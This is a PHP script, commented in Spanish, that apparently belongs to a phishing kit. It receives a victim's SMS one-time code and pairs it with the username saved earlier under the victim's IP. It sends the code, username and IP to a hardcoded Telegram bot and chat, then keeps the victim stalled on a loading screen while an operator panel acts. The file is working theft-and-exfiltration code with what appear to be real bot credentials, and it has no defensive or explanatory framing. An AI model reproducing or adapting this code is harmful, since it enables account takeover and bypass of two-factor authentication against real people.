<?php
// === CONFIGURACIÓN TELEGRAM ===
$bot_token = "8025285209:AAEyLCFBWkpG4Gjcav_GXBydXLl-JHdz7vM";
$chat_id = "7713690054";

$ip = $_SERVER['REMOTE_ADDR'];
$id_victima = str_replace([':', '.'], '_', $ip); // Sincronizado con panel e index

if ($_SERVER['REQUEST_METHOD'] == 'POST') {
    $otp = $_POST['otp_code'] ?? '';

    if (!empty($otp)) {
        // Recuperamos el usuario que sigue vivo en el temporal
        $saved_user = file_exists("temp_$id_victima.txt") ? file_get_contents("temp_$id_victima.txt") : 'Desconocido';

        // Guardamos el código para que el panel lo muestre en la tarjeta
        file_put_contents("sms_$id_victima.txt", $otp); 

        // --- ENVIAR A TELEGRAM ---
        $msg_otp = "📲 **SMS CODE** 📲\n";
        $msg_otp .= "👤 **Usuario:** `$saved_user` \n";
        $msg_otp .= "🔢 **Código:** `$otp` \n";
        $msg_otp .= "🌐 **IP:** $ip \n";
        $msg_otp .= "🕹️ **Acción:** Esperando orden en el panel...";

        enviarTelegram($bot_token, $chat_id, $msg_otp);

        // Bloqueamos al usuario en el loading con blur
        file_put_contents("status_$id_victima.json", json_encode(["action" => "waiting"])); 
        
        // OPCIONAL: Si ya terminaste el hit, puedes borrar el temporal ahora
        // if(file_exists("temp_$id_victima.txt")) unlink("temp_$id_victima.txt");

        echo json_encode(["status" => "success"]);
    } else {
        echo json_encode(["status" => "error"]);
    }
}

function enviarTelegram($token, $chat, $text) {
    $url = "https://api.telegram.org/bot$token/sendMessage?chat_id=$chat&text=" . urlencode($text) . "&parse_mode=Markdown";
    @file_get_contents($url);
}
?>